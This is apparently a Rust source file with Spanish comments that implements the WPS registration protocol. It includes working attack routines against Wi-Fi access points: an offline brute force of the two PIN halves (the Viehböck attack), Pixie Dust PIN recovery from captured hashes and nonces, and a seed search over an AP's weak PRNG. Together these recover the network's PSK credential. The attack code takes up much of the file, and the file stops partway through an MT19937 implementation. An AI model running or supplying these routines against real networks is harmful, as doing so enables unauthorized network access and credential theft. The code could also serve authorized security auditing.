    fn keys(&self) -> Result<&DerivedKeys, WpsError> {
        self.keys.as_ref().ok_or(WpsError::NoKeys)
    }

    fn check_type_cfg(tlvs: &[(u16, Vec<u8>)], expect: u8, first_half_ctx: bool) -> Result<(), WpsError> {
        let mt = wps_attr_get(tlvs, TAG_MSG_TYPE).and_then(|v| v.first().copied()).unwrap_or(0);
        if mt != expect {
            return Err(WpsError::BadMsgType(mt));
        }
        if let Some(c) = wps_attr_get(tlvs, TAG_CONFIG_ERROR) {
            if c.len() >= 2 {
                let code = u16::from_be_bytes([c[0], c[1]]);
                if code != CFG_NO_ERROR {
                    return Err(if first_half_ctx && code == CFG_DEV_PWD_AUTH_FAILURE {
                        WpsError::FirstHalfRejected(code)
                    } else {
                        WpsError::Config(code)
                    });
                }
            }
        }
        Ok(())
    }

    fn verify_auth(&self, prev: &[u8], payload: &[u8]) -> Result<(), WpsError> {
        let keys = self.keys()?;
        if verify_authenticator(&keys.authkey, prev, payload) {
            Ok(())
        } else {
            Err(WpsError::BadAuthenticator)
        }
    }

    fn decrypt_and_verify_kwa(&self, tlvs: &[(u16, Vec<u8>)]) -> Result<Vec<(u16, Vec<u8>)>, WpsError> {
        let keys = self.keys()?;
        let enc = wps_attr_get(tlvs, TAG_ENCR_SETTINGS).ok_or(WpsError::MissingAttr(TAG_ENCR_SETTINGS))?;
        let plain = decrypt_settings(&keys.kek, enc).ok_or(WpsError::DecryptFailed)?;
        let (stripped, kwa) = strip_tlv(&plain, TAG_KEY_WRAP_AUTH);
        let kwa = kwa.ok_or(WpsError::MissingAttr(TAG_KEY_WRAP_AUTH))?;
        let mac = hmac_sha256(&keys.authkey, &[&stripped]);
        if kwa.len() != 8 || mac[..8] != kwa[..] {
            return Err(WpsError::BadKeyWrapAuth);
        }
        Ok(wps_parse_tlvs(&stripped))
    }

    /// Procesa M2: deriva claves y verifica el Authenticator (prev = M1).
    pub fn process_m2(&mut self, payload: &[u8], prev_m1: &[u8], pin: &[u8]) -> Result<(), WpsError> {
        let tlvs = wps_parse_tlvs(payload);
        Self::check_type_cfg(&tlvs, MSG_M2, false)?;
        let nonce_e_echo = wps_attr_get(&tlvs, TAG_ENROLLEE_NONCE).ok_or(WpsError::MissingAttr(TAG_ENROLLEE_NONCE))?;
        if nonce_e_echo != self.nonce_e.as_slice() {
            return Err(WpsError::BadMsgType(0xEE));
        }
        let nonce_r = wps_attr_get(&tlvs, TAG_REGISTRAR_NONCE).ok_or(WpsError::MissingAttr(TAG_REGISTRAR_NONCE))?;
        if nonce_r.len() != 16 {
            return Err(WpsError::BadAttrLen(TAG_REGISTRAR_NONCE));
        }
        self.nonce_r.copy_from_slice(nonce_r);
        let pub_r = wps_attr_get(&tlvs, TAG_PUBLIC_KEY).ok_or(WpsError::MissingAttr(TAG_PUBLIC_KEY))?;
        if pub_r.len() != 192 {
            return Err(WpsError::BadAttrLen(TAG_PUBLIC_KEY));
        }
        self.pub_r.copy_from_slice(pub_r);
        let shared = dh_shared(&self.pub_r, &self.privk);
        let keys = derive_keys_from_shared(&shared, &self.nonce_e, &self.mac_e, &self.nonce_r);
        let (p1, p2) = derive_psk_halves(&keys.authkey, pin);
        self.psk1 = p1;
        self.psk2 = p2;
        self.keys = Some(keys);
        self.verify_auth(prev_m1, payload)
    }

    /// Construye M3 con sales dadas (el llamador genera aleatorias en vivo).
    pub fn build_m3(&mut self, prev_m2: &[u8], es1: [u8; 16], es2: [u8; 16]) -> Result<Vec<u8>, WpsError> {
        let keys = self.keys()?.authkey;
        self.es1 = es1;
        self.es2 = es2;
        let eh1 = hmac_sha256(&keys, &[&self.es1, &self.psk1, &self.pub_e, &self.pub_r]);
        let eh2 = hmac_sha256(&keys, &[&self.es2, &self.psk2, &self.pub_e, &self.pub_r]);
        let mut m = Vec::with_capacity(160);
        m.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
        m.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M3]));
        m.extend_from_slice(&wps_attr(TAG_REGISTRAR_NONCE, &self.nonce_r));
        m.extend_from_slice(&wps_attr(TAG_E_HASH1, &eh1));
        m.extend_from_slice(&wps_attr(TAG_E_HASH2, &eh2));
        append_authenticator(&keys, prev_m2, &mut m);
        Ok(m)
    }

    pub fn es1(&self) -> [u8; 16] {
        self.es1
    }
    pub fn es2(&self) -> [u8; 16] {
        self.es2
    }

    /// Procesa M4: verifica Authenticator (prev = M3), descifra R-S1 y
    /// comprueba R-Hash1 → prueba la primera mitad del PIN.
    pub fn process_m4(&mut self, payload: &[u8], prev_m3: &[u8]) -> Result<(), WpsError> {
        let tlvs = wps_parse_tlvs(payload);
        Self::check_type_cfg(&tlvs, MSG_M4, true)?;
        self.verify_auth(prev_m3, payload)?;
        let r_hash1 = wps_attr_get(&tlvs, TAG_R_HASH1).ok_or(WpsError::MissingAttr(TAG_R_HASH1))?;
        if r_hash1.len() != 32 {
            return Err(WpsError::BadAttrLen(TAG_R_HASH1));
        }
        // R-Hash2 queda commiteado en M4; se verificará en M6 (hostap).
        let r_hash2 = wps_attr_get(&tlvs, TAG_R_HASH2).ok_or(WpsError::MissingAttr(TAG_R_HASH2))?;
        if r_hash2.len() != 32 {
            return Err(WpsError::BadAttrLen(TAG_R_HASH2));
        }
        self.r_hash2_saved.copy_from_slice(r_hash2);
        let plain = self.decrypt_and_verify_kwa(&tlvs)?;
        let rs1 = wps_attr_get(&plain, TAG_R_SNONCE1).ok_or(WpsError::MissingAttr(TAG_R_SNONCE1))?;
        if rs1.len() != 16 {
            return Err(WpsError::BadAttrLen(TAG_R_SNONCE1));
        }
        let keys = self.keys()?.authkey;
        let expect = hmac_sha256(&keys, &[rs1, &self.psk1, &self.pub_e, &self.pub_r]);
        if expect.as_slice() != r_hash1 {
            return Err(WpsError::FirstHalfMismatch);
        }
        Ok(())
    }

    fn build_m5_m7(&self, prev: &[u8], msg_type: u8, es: &[u8; 16], iv: &[u8; 16]) -> Result<Vec<u8>, WpsError> {
        let keys = self.keys()?;
        let mut plain = Vec::with_capacity(64);
        plain.extend_from_slice(&wps_attr(if msg_type == MSG_M5 { TAG_E_SNONCE1 } else { TAG_E_SNONCE2 }, es));
        // KeyWrapAuth dentro del plain (HMAC sobre el plain hasta aquí).
        let kwa = hmac_sha256(&keys.authkey, &[&plain]);
        plain.extend_from_slice(&wps_attr(TAG_KEY_WRAP_AUTH, &kwa[..8]));
        let enc = encrypt_settings(&keys.kek, iv, &plain);
        let mut m = Vec::with_capacity(160);
        m.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
        m.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[msg_type]));
        m.extend_from_slice(&wps_attr(TAG_REGISTRAR_NONCE, &self.nonce_r));
        m.extend_from_slice(&wps_attr(TAG_ENCR_SETTINGS, &enc));
        append_authenticator(&keys.authkey, prev, &mut m);
        Ok(m)
    }

    pub fn build_m5(&self, prev_m4: &[u8], iv: &[u8; 16]) -> Result<Vec<u8>, WpsError> {
        self.build_m5_m7(prev_m4, MSG_M5, &self.es1, iv)
    }

    /// Procesa M6: descifra R-S2 y comprueba R-Hash2 (commiteado en M4,
    /// guardado en la sesión) → segunda mitad probada.
    pub fn process_m6(&mut self, payload: &[u8], prev_m5: &[u8]) -> Result<(), WpsError> {
        let tlvs = wps_parse_tlvs(payload);
        Self::check_type_cfg(&tlvs, MSG_M6, false)?;
        self.verify_auth(prev_m5, payload)?;
        let plain = self.decrypt_and_verify_kwa(&tlvs)?;
        let rs2 = wps_attr_get(&plain, TAG_R_SNONCE2).ok_or(WpsError::MissingAttr(TAG_R_SNONCE2))?;
        if rs2.len() != 16 {
            return Err(WpsError::BadAttrLen(TAG_R_SNONCE2));
        }
        let keys = self.keys()?.authkey;
        let expect = hmac_sha256(&keys, &[rs2, &self.psk2, &self.pub_e, &self.pub_r]);
        if expect.as_slice() != self.r_hash2_saved.as_slice() {
            return Err(WpsError::SecondHalfMismatch);
        }
        Ok(())
    }

    pub fn build_m7(&self, prev_m6: &[u8], iv: &[u8; 16]) -> Result<Vec<u8>, WpsError> {
        self.build_m5_m7(prev_m6, MSG_M7, &self.es2, iv)
    }

    /// Procesa M8: descifra el Credential y lo devuelve (único éxito válido:
    /// PSK real parseada, cont. 113).
    pub fn process_m8(&mut self, payload: &[u8], prev_m7: &[u8]) -> Result<Credential, WpsError> {
        let tlvs = wps_parse_tlvs(payload);
        Self::check_type_cfg(&tlvs, MSG_M8, false)?;
        self.verify_auth(prev_m7, payload)?;
        let plain = self.decrypt_and_verify_kwa(&tlvs)?;
        let cred_bytes = wps_attr_get(&plain, TAG_CRED).ok_or(WpsError::MissingAttr(TAG_CRED))?;
        parse_credential(cred_bytes).ok_or(WpsError::BadCredential)
    }

    /// Recupera offline la primera mitad del PIN desde el M4 (R-Hash1) sin
    /// conocer el PIN (ataque de Viehböck): prueba las 10.000 mitades de 4
    /// dígitos. Las claves DH/AuthKey no dependen del PIN, así que la sesión
    /// queda lista para enviar M5 con `build_m5`.
    pub fn brute_first_half(&mut self, payload: &[u8], prev_m3: &[u8]) -> Result<u16, WpsError> {
        let tlvs = wps_parse_tlvs(payload);
        Self::check_type_cfg(&tlvs, MSG_M4, true)?;
        self.verify_auth(prev_m3, payload)?;
        let r_hash1 = wps_attr_get(&tlvs, TAG_R_HASH1).ok_or(WpsError::MissingAttr(TAG_R_HASH1))?;
        let r_hash2 = wps_attr_get(&tlvs, TAG_R_HASH2).ok_or(WpsError::MissingAttr(TAG_R_HASH2))?;
        if r_hash1.len() != 32 || r_hash2.len() != 32 {
            return Err(WpsError::BadAttrLen(TAG_R_HASH1));
        }
        self.r_hash2_saved.copy_from_slice(r_hash2);
        let plain = self.decrypt_and_verify_kwa(&tlvs)?;
        let rs1 = wps_attr_get(&plain, TAG_R_SNONCE1).ok_or(WpsError::MissingAttr(TAG_R_SNONCE1))?;
        if rs1.len() != 16 {
            return Err(WpsError::BadAttrLen(TAG_R_SNONCE1));
        }
        let authkey = self.keys()?.authkey;
        for p1 in 0u16..10000 {
            let half = format!("{p1:04}");
            let psk1 = psk_from_pixie_half(&authkey, half.as_bytes());
            let expect = hmac_sha256(&authkey, &[rs1, &psk1, &self.pub_e, &self.pub_r]);
            if expect.as_slice() == r_hash1 {
                self.psk1 = psk1;
                self.p1_found = Some(p1);
                return Ok(p1);
            }
        }
        Err(WpsError::FirstHalfMismatch)
    }

    /// Recupera offline la segunda mitad del PIN desde R-Hash2 (M4) y R-S2
    /// (M6). Con P1 conocida respeta el checksum estándar (000-999); si no,
    /// cae a 4 dígitos. Deja la sesión lista para enviar M7 con `build_m7`.
    pub fn brute_second_half(&mut self, payload: &[u8], prev_m5: &[u8]) -> Result<[u8; 4], WpsError> {
        let tlvs = wps_parse_tlvs(payload);
        Self::check_type_cfg(&tlvs, MSG_M6, false)?;
        self.verify_auth(prev_m5, payload)?;
        let plain = self.decrypt_and_verify_kwa(&tlvs)?;
        let rs2 = wps_attr_get(&plain, TAG_R_SNONCE2).ok_or(WpsError::MissingAttr(TAG_R_SNONCE2))?;
        if rs2.len() != 16 {
            return Err(WpsError::BadAttrLen(TAG_R_SNONCE2));
        }
        let authkey = self.keys()?.authkey;
        let rh2 = self.r_hash2_saved;
        let pke = self.pub_e;
        let pkr = self.pub_r;
        let check = |half: &[u8]| -> Option<[u8; 16]> {
            let psk2 = psk_from_pixie_half(&authkey, half);
            let expect = hmac_sha256(&authkey, &[rs2, &psk2, &pke, &pkr]);
            if expect == rh2 { Some(psk2) } else { None }
        };
        if let Some(p1) = self.p1_found {
            for p2 in 0u16..1000 {
                let c = wps_pin_checksum(p1 as u32 * 1000 + p2 as u32);
                let s = format!("{p2:03}{c}");
                if let Some(psk2) = check(s.as_bytes()) {
                    self.psk2 = psk2;
                    let mut out = [0u8; 4];
                    out.copy_from_slice(s.as_bytes());
                    return Ok(out);
                }
            }
        }
        for p2 in 0u16..10000 {
            let s = format!("{p2:04}");
            if let Some(psk2) = check(s.as_bytes()) {
                self.psk2 = psk2;
                let mut out = [0u8; 4];
                out.copy_from_slice(s.as_bytes());
                return Ok(out);
            }
        }
        Err(WpsError::SecondHalfMismatch)
    }
}

// ── Sesión registrador (espejo del enrollee para Pixie live) ────────────────
// El AIC actua como registrador: construye M2/M4/M6/M8 y procesa M1/M3/M5/M7.
// Permite capturar PKE/PKR/E-Hash1/2/AuthKey/E-S1/E-S2 de un objetivo enrollee.

pub struct RegistrarSession {
    pub mac_r: [u8; 6],
    pub uuid_r: [u8; 16],
    pub nonce_r: [u8; 16],
    pub pub_r: [u8; 192],
    privk: BigUint,
    keys: Option<DerivedKeys>,
    psk1: [u8; 16],
    psk2: [u8; 16],
    es1: [u8; 16],
    es2: [u8; 16],
    pub nonce_e: [u8; 16],
    pub pub_e: [u8; 192],
    pub mac_e: [u8; 6],
    e_hash1: [u8; 32],
    e_hash2: [u8; 32],
    e_s1: [u8; 16],
    e_s2: [u8; 16],
    pin: [u8; 8],
}

impl RegistrarSession {
    pub fn new(
        mac_r: [u8; 6],
        uuid_r: [u8; 16],
        nonce_r: [u8; 16],
        privk: BigUint,
        pin: &[u8; 8],
    ) -> RegistrarSession {
        let pub_r = dh_pubkey(&privk);
        RegistrarSession {
            mac_r,
            uuid_r,
            nonce_r,
            pub_r,
            privk,
            keys: None,
            psk1: [0; 16],
            psk2: [0; 16],
            es1: [0; 16],
            es2: [0; 16],
            nonce_e: [0; 16],
            pub_e: [0; 192],
            mac_e: [0; 6],
            e_hash1: [0; 32],
            e_hash2: [0; 32],
            e_s1: [0; 16],
            e_s2: [0; 16],
            pin: *pin,
        }
    }

    fn keys(&self) -> Result<&DerivedKeys, WpsError> {
        self.keys.as_ref().ok_or(WpsError::NoKeys)
    }

    fn check_type_cfg(tlvs: &[(u16, Vec<u8>)], expect: u8, _first_half_ctx: bool) -> Result<(), WpsError> {
        let mt = wps_attr_get(tlvs, TAG_MSG_TYPE).and_then(|v| v.first().copied()).unwrap_or(0);
        if mt != expect {
            return Err(WpsError::BadMsgType(mt));
        }
        if let Some(c) = wps_attr_get(tlvs, TAG_CONFIG_ERROR) {
            if c.len() >= 2 {
                let code = u16::from_be_bytes([c[0], c[1]]);
                if code != CFG_NO_ERROR {
                    return Err(WpsError::Config(code));
                }
            }
        }
        Ok(())
    }

    fn verify_auth(&self, prev: &[u8], payload: &[u8]) -> Result<(), WpsError> {
        let keys = self.keys()?;
        if verify_authenticator(&keys.authkey, prev, payload) {
            Ok(())
        } else {
            Err(WpsError::BadAuthenticator)
        }
    }

    fn decrypt_and_verify_kwa(&self, tlvs: &[(u16, Vec<u8>)]) -> Result<Vec<(u16, Vec<u8>)>, WpsError> {
        let keys = self.keys()?;
        let enc = wps_attr_get(tlvs, TAG_ENCR_SETTINGS).ok_or(WpsError::MissingAttr(TAG_ENCR_SETTINGS))?;
        let plain = decrypt_settings(&keys.kek, enc).ok_or(WpsError::DecryptFailed)?;
        let (stripped, kwa) = strip_tlv(&plain, TAG_KEY_WRAP_AUTH);
        let kwa = kwa.ok_or(WpsError::MissingAttr(TAG_KEY_WRAP_AUTH))?;
        let mac = hmac_sha256(&keys.authkey, &[&stripped]);
        if kwa.len() != 8 || mac[..8] != kwa[..] {
            return Err(WpsError::BadKeyWrapAuth);
        }
        Ok(wps_parse_tlvs(&stripped))
    }

    /// Procesa M1 del enrollee: deriva claves y guarda nonce/MAC/PKE.
    pub fn process_m1(&mut self, payload: &[u8]) -> Result<(), WpsError> {
        let tlvs = wps_parse_tlvs(payload);
        let mt = wps_attr_get(&tlvs, TAG_MSG_TYPE).and_then(|v| v.first().copied()).unwrap_or(0);
        if mt != MSG_M1 {
            return Err(WpsError::BadMsgType(mt));
        }
        let nonce_e = wps_attr_get(&tlvs, TAG_ENROLLEE_NONCE).ok_or(WpsError::MissingAttr(TAG_ENROLLEE_NONCE))?;
        if nonce_e.len() != 16 {
            return Err(WpsError::BadAttrLen(TAG_ENROLLEE_NONCE));
        }
        let mac_e = wps_attr_get(&tlvs, TAG_MAC_ADDR).ok_or(WpsError::MissingAttr(TAG_MAC_ADDR))?;
        if mac_e.len() != 6 {
            return Err(WpsError::BadAttrLen(TAG_MAC_ADDR));
        }
        let pub_e = wps_attr_get(&tlvs, TAG_PUBLIC_KEY).ok_or(WpsError::MissingAttr(TAG_PUBLIC_KEY))?;
        if pub_e.len() != 192 {
            return Err(WpsError::BadAttrLen(TAG_PUBLIC_KEY));
        }
        let mut nonce_e_arr = [0u8; 16];
        nonce_e_arr.copy_from_slice(nonce_e);
        let mut mac_e_arr = [0u8; 6];
        mac_e_arr.copy_from_slice(mac_e);
        let mut pub_e_arr = [0u8; 192];
        pub_e_arr.copy_from_slice(pub_e);
        let nonce_e = nonce_e_arr;
        let mac_e = mac_e_arr;
        let pub_e = pub_e_arr;
        let shared = dh_shared(&pub_e, &self.privk);
        let keys = derive_keys_from_shared(&shared, &nonce_e, &mac_e, &self.nonce_r);
        let (p1, p2) = derive_psk_halves(&keys.authkey, &self.pin);
        self.nonce_e = nonce_e;
        self.mac_e = mac_e;
        self.pub_e = pub_e;
        self.keys = Some(keys);
        self.psk1 = p1;
        self.psk2 = p2;
        Ok(())
    }

    /// Fija el PIN de la sesión (p. ej. tras recuperarlo con Pixie) y
    /// recalcula PSK1/PSK2 si las claves ya se derivaron (M1 procesado).
    pub fn set_pin(&mut self, pin: [u8; 8]) {
        self.pin = pin;
        if let Some(k) = &self.keys {
            let (p1, p2) = derive_psk_halves(&k.authkey, &pin);
            self.psk1 = p1;
            self.psk2 = p2;
        }
    }

    /// Pixie: busca la semilla del PRNG del enrollee (AP) y recupera el PIN.
    /// Requiere M1 procesado (PKE/nonce/MAC) y M3 (E-Hash1/2). Devuelve la
    /// semilla y el PIN si alguna semilla de `seed_start..+seed_count` casa.
    pub fn pixie_recover_pin_from_seeds(
        &self,
        seed_start: u64,
        seed_count: u64,
        model: PixiePrng,
    ) -> Option<PixieSeedHit> {
        self.keys.as_ref()?;
        pixie_recover_from_seeds(
            &self.pub_e,
            &self.pub_r,
            &self.privk,
            &self.nonce_e,
            &self.mac_e,
            &self.nonce_r,
            &self.e_hash1,
            &self.e_hash2,
            seed_start,
            seed_count,
            model,
        )
    }

    /// Construye M2 (registrador) a partir de M1.
    pub fn build_m2(&self, prev_m1: &[u8]) -> Result<Vec<u8>, WpsError> {
        let keys = self.keys()?.authkey;
        let mut m = Vec::with_capacity(256);
        m.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
        m.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M2]));
        m.extend_from_slice(&wps_attr(TAG_ENROLLEE_NONCE, &self.nonce_e));
        m.extend_from_slice(&wps_attr(TAG_REGISTRAR_NONCE, &self.nonce_r));
        m.extend_from_slice(&wps_attr(TAG_PUBLIC_KEY, &self.pub_r));
        append_authenticator(&keys, prev_m1, &mut m);
        Ok(m)
    }

    /// Procesa M3 del enrollee y guarda E-Hash1/2.
    pub fn process_m3(&mut self, payload: &[u8], prev_m2: &[u8]) -> Result<(), WpsError> {
        let tlvs = wps_parse_tlvs(payload);
        Self::check_type_cfg(&tlvs, MSG_M3, false)?;
        self.verify_auth(prev_m2, payload)?;
        let eh1 = wps_attr_get(&tlvs, TAG_E_HASH1).ok_or(WpsError::MissingAttr(TAG_E_HASH1))?;
        let eh2 = wps_attr_get(&tlvs, TAG_E_HASH2).ok_or(WpsError::MissingAttr(TAG_E_HASH2))?;
        if eh1.len() != 32 || eh2.len() != 32 {
            return Err(WpsError::BadAttrLen(TAG_E_HASH1));
        }
        let mut eh1_arr = [0u8; 32];
        eh1_arr.copy_from_slice(eh1);
        let mut eh2_arr = [0u8; 32];
        eh2_arr.copy_from_slice(eh2);
        let eh1 = eh1_arr;
        let eh2 = eh2_arr;
        self.e_hash1 = eh1;
        self.e_hash2 = eh2;
        Ok(())
    }

    /// Construye M4 (registrador) con R-Hash1/2 y R-S1/R-S2 cifrados.
    pub fn build_m4(
        &self,
        prev_m3: &[u8],
        es1: [u8; 16],
        es2: [u8; 16],
        iv: &[u8; 16],
    ) -> Result<Vec<u8>, WpsError> {
        let keys = self.keys()?;
        let rh1 = hmac_sha256(&keys.authkey, &[&es1, &self.psk1, &self.pub_e, &self.pub_r]);
        let rh2 = hmac_sha256(&keys.authkey, &[&es2, &self.psk2, &self.pub_e, &self.pub_r]);
        let mut plain = Vec::with_capacity(64);
        plain.extend_from_slice(&wps_attr(TAG_R_SNONCE1, &es1));
        let kwa = hmac_sha256(&keys.authkey, &[&plain]);
        plain.extend_from_slice(&wps_attr(TAG_KEY_WRAP_AUTH, &kwa[..8]));
        let enc = encrypt_settings(&keys.kek, iv, &plain);
        let mut m = Vec::with_capacity(256);
        m.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
        m.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M4]));
        m.extend_from_slice(&wps_attr(TAG_REGISTRAR_NONCE, &self.nonce_r));
        m.extend_from_slice(&wps_attr(TAG_R_HASH1, &rh1));
        m.extend_from_slice(&wps_attr(TAG_R_HASH2, &rh2));
        m.extend_from_slice(&wps_attr(TAG_ENCR_SETTINGS, &enc));
        append_authenticator(&keys.authkey, prev_m3, &mut m);
        Ok(m)
    }

    /// Procesa M5 del enrollee y extrae E-S1.
    pub fn process_m5(&mut self, payload: &[u8], prev_m4: &[u8]) -> Result<(), WpsError> {
        let tlvs = wps_parse_tlvs(payload);
        Self::check_type_cfg(&tlvs, MSG_M5, false)?;
        self.verify_auth(prev_m4, payload)?;
        let plain = self.decrypt_and_verify_kwa(&tlvs)?;
        let es1 = wps_attr_get(&plain, TAG_E_SNONCE1).ok_or(WpsError::MissingAttr(TAG_E_SNONCE1))?;
        if es1.len() != 16 {
            return Err(WpsError::BadAttrLen(TAG_E_SNONCE1));
        }
        let mut es1_arr = [0u8; 16];
        es1_arr.copy_from_slice(es1);
        let es1 = es1_arr;
        self.es1 = es1;
        self.e_s1 = es1;
        Ok(())
    }

    /// Construye M6 (registrador) con R-S2 cifrado.
    pub fn build_m6(
        &self,
        prev_m5: &[u8],
        es2: [u8; 16],
        iv: &[u8; 16],
    ) -> Result<Vec<u8>, WpsError> {
        let keys = self.keys()?;
        let mut plain = Vec::with_capacity(64);
        plain.extend_from_slice(&wps_attr(TAG_R_SNONCE2, &es2));
        let kwa = hmac_sha256(&keys.authkey, &[&plain]);
        plain.extend_from_slice(&wps_attr(TAG_KEY_WRAP_AUTH, &kwa[..8]));
        let enc = encrypt_settings(&keys.kek, iv, &plain);
        let mut m = Vec::with_capacity(256);
        m.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
        m.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M6]));
        m.extend_from_slice(&wps_attr(TAG_REGISTRAR_NONCE, &self.nonce_r));
        m.extend_from_slice(&wps_attr(TAG_ENCR_SETTINGS, &enc));
        append_authenticator(&keys.authkey, prev_m5, &mut m);
        Ok(m)
    }

    /// Procesa M7 del enrollee y extrae E-S2.
    pub fn process_m7(&mut self, payload: &[u8], prev_m6: &[u8]) -> Result<(), WpsError> {
        let tlvs = wps_parse_tlvs(payload);
        Self::check_type_cfg(&tlvs, MSG_M7, false)?;
        self.verify_auth(prev_m6, payload)?;
        let plain = self.decrypt_and_verify_kwa(&tlvs)?;
        let es2 = wps_attr_get(&plain, TAG_E_SNONCE2).ok_or(WpsError::MissingAttr(TAG_E_SNONCE2))?;
        if es2.len() != 16 {
            return Err(WpsError::BadAttrLen(TAG_E_SNONCE2));
        }
        let mut es2_arr = [0u8; 16];
        es2_arr.copy_from_slice(es2);
        let es2 = es2_arr;
        self.es2 = es2;
        self.e_s2 = es2;
        Ok(())
    }

    /// Construye M8 (registrador) con el Credential (PSK de red) cifrado.
    pub fn build_m8(
        &self,
        prev_m7: &[u8],
        credential: &[u8],
        iv: &[u8; 16],
    ) -> Result<Vec<u8>, WpsError> {
        let keys = self.keys()?;
        let mut plain = Vec::with_capacity(128);
        plain.extend_from_slice(&wps_attr(TAG_CRED, credential));
        let kwa = hmac_sha256(&keys.authkey, &[&plain]);
        plain.extend_from_slice(&wps_attr(TAG_KEY_WRAP_AUTH, &kwa[..8]));
        let enc = encrypt_settings(&keys.kek, iv, &plain);
        let mut m = Vec::with_capacity(256);
        m.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
        m.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M8]));
        m.extend_from_slice(&wps_attr(TAG_ENCR_SETTINGS, &enc));
        append_authenticator(&keys.authkey, prev_m7, &mut m);
        Ok(m)
    }

    /// Valores para `pixie_recover_pin`: PKE/PKR/E-Hash1/2/AuthKey/E-S1/E-S2.
    pub fn pixie_inputs(
        &self,
    ) -> (
        [u8; 192],
        [u8; 192],
        [u8; 32],
        [u8; 32],
        [u8; 32],
        [u8; 16],
        [u8; 16],
    ) {
        let auth = self.keys.as_ref().map(|k| k.authkey).unwrap_or([0; 32]);
        (
            self.pub_e,
            self.pub_r,
            self.e_hash1,
            self.e_hash2,
            auth,
            self.e_s1,
            self.e_s2,
        )
    }
}

// ── PIN WPS: 8 dígitos = P1 (4) + P2 (3) + checksum ────────────────────────

/// Construye el PIN WPS de 8 dígitos a partir de sus dos mitades:
/// `p1` (0..=9999) y `p2` (0..=999); el checksum se calcula sobre los 7
/// primeros dígitos con el algoritmo estándar (`wps_pin_checksum`).
pub fn wps_pin_from_halves(p1: u16, p2: u16) -> Option<[u8; 8]> {
    if p1 > 9999 || p2 > 999 {
        return None;
    }
    let prefix = p1 as u32 * 1000 + p2 as u32;
    let c = wps_pin_checksum(prefix);
    let s = format!("{p1:04}{p2:03}{c}");
    let mut out = [0u8; 8];
    out.copy_from_slice(s.as_bytes());
    Some(out)
}

// ── Pixie Dust (offline) ────────────────────────────────────────────────────
// Igual que pixiewps: con AuthKey, PKE/PKR, E-Hash1/2 y E-S1/E-S2 prueba las
// 10.000 primeras mitades y luego las 1000 segundas (checksum), sin tocar el
// AP. El AuthKey/KEK salen de un DH pequeño (PKr=2) o de un Reaver/Bully
// modificado; el llamador los aporta. No simula PSK: solo deriva el PIN.

/// PSK1/PSK2 de una mitad de 4 bytes (HMAC(AuthKey, half)[..16]).
pub fn psk_from_pixie_half(authkey: &[u8; 32], half: &[u8]) -> [u8; 16] {
    let mac = hmac_sha256(authkey, &[half]);
    let mut psk = [0u8; 16];
    psk.copy_from_slice(&mac[..16]);
    psk
}

fn check_pixie_half(
    authkey: &[u8; 32],
    half: &[u8],
    es: &[u8; 16],
    pke: &[u8; 192],
    pkr: &[u8; 192],
    ehash: &[u8; 32],
) -> bool {
    let psk = psk_from_pixie_half(authkey, half);
    let mut buf = [0u8; 16 + 16 + 192 + 192];
    buf[..16].copy_from_slice(es);
    buf[16..32].copy_from_slice(&psk);
    buf[32..224].copy_from_slice(pke);
    buf[224..416].copy_from_slice(pkr);
    hmac_sha256(authkey, &[&buf[..]]) == *ehash
}

/// Recupera el PIN WPS de 8 dígitos (P1 0000-9999 + P2 000-999 + checksum)
/// a partir de M1/M2/M3/M5/M7 ya capturados y la sesión (AuthKey, E-S1/E-S2).
/// `None` si no hay coincidencia (AP no vulnerable/inputs incompletos).
pub fn pixie_recover_pin(
    authkey: &[u8; 32],
    pke: &[u8; 192],
    pkr: &[u8; 192],
    e_hash1: &[u8; 32],
    e_hash2: &[u8; 32],
    e_s1: &[u8; 16],
    e_s2: &[u8; 16],
) -> Option<[u8; 8]> {
    for p1 in 0u16..10000 {
        let h1 = format!("{p1:04}").into_bytes();
        if !check_pixie_half(authkey, &h1, e_s1, pke, pkr, e_hash1) {
            continue;
        }
        for p2 in 0u16..1000 {
            let prefix = p1 as u32 * 1000 + p2 as u32;
            let c = wps_pin_checksum(prefix);
            let pin = format!("{p1:04}{p2:03}{c}");
            let h2 = &pin.as_bytes()[4..8];
            if check_pixie_half(authkey, h2, e_s2, pke, pkr, e_hash2) {
                let mut out = [0u8; 8];
                out.copy_from_slice(pin.as_bytes());
                return Some(out);
            }
        }
        // Fallback para APs con checksum no estándar: P2 de 4 dígitos.
        for p2 in 0u16..10000 {
            let pin = format!("{p1:04}{p2:04}");
            let h2 = &pin.as_bytes()[4..8];
            if check_pixie_half(authkey, h2, e_s2, pke, pkr, e_hash2) {
                let mut out = [0u8; 8];
                out.copy_from_slice(pin.as_bytes());
                return Some(out);
            }
        }
    }
    None
}

// ── Pixie Dust: recuperación del PRNG del AP ───────────────────────────────
// El chip del AP genera en un único flujo de PRNG su clave privada DH y sus
// nonces secretos E-S1/E-S2. Con una semilla candidata se reconstruye el flujo,
// se comprueba si la clave pública DH derivada coincide con la del AP (M1) y,
// si coincide, se derivan las claves con nuestra privada de registrador y se
// prueban las mitades del PIN contra E-Hash1/2 (M3/M5).

/// Modelo de PRNG del AP.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PixiePrng {
    /// Flujo = SHA-256(seed_be8 || contador_be4) concatenado. Genérico.
    Sha256Ctr,
    /// Mersenne Twister MT19937 sembrado con `seed as u32` (habitual en
    /// firmwares embebidos); palabras u32 big-endian concatenadas.
    Mt19937,
}

struct Mt19937 {
    mt: [u32; 624],
    idx: usize,
}

impl Mt19937 {
    fn new(seed: u32) -> Mt19937 {
        let mut mt = [0u32; 624];
        mt[0] = seed;
        for i in 1..624 {
            mt[i] = 1812433253u32
                .wrapping_mul(mt[i - 1] ^ (mt[i - 1] >> 30))
                .wrapping_add(i as u32);
        }
        Mt19937 { mt, idx: 624 }
    }

    fn next_u32(&mut self) -> u32 {
        if self.idx >= 624 {
            for i in 0..624 {
